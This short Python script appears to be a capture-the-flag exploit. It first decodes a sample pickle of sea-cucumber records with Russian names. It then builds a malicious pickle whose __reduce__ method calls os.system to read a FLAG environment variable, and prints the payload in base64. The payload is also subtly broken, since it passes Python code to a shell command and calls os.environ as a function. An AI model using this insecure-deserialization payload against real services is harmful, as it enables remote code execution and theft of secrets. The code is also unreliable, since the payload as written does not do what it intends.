s = 'gASVwAAAAAAAAABdlCh9lCiMBG5hbWWUjCrQntCx0YvRh9C90YvQuSDQvNC+0YDRgdC60L7QuSDQvtCz0YPRgNC10YaUjAVjb3VudJRLAowEZ2xvd5SJdX2UKGgCjDDQodCy0LXRgtGP0YnQuNC50YHRjyDQvNC+0YDRgdC60L7QuSDQvtCz0YPRgNC10YaUaARLAWgFiHV9lChoAowh0JrQvtGA0LDQu9C70L7QstGL0Lkg0L7Qs9GD0YDQtdGGlGgESwNoBYl1ZS4='
import base64, pickle, os
s = base64.b64decode('gASVwAAAAAAAAABdlCh9lCiMBG5hbWWUjCrQntCx0YvRh9C90YvQuSDQvNC+0YDRgdC60L7QuSDQvtCz0YPRgNC10YaUjAVjb3VudJRLAowEZ2xvd5SJdX2UKGgCjDDQodCy0LXRgtGP0YnQuNC50YHRjyDQvNC+0YDRgdC60L7QuSDQvtCz0YPRgNC10YaUaARLAWgFiHV9lChoAowh0JrQvtGA0LDQu9C70L7QstGL0Lkg0L7Qs9GD0YDQtdGGlGgESwNoBYl1ZS4=')
s = pickle.loads(s)
class P(object):
    def __reduce__(self):
        return (os.system, ("__import__('os').environ('FLAG')",))
print(base64.b64encode(pickle.dumps(P())))
print(s)
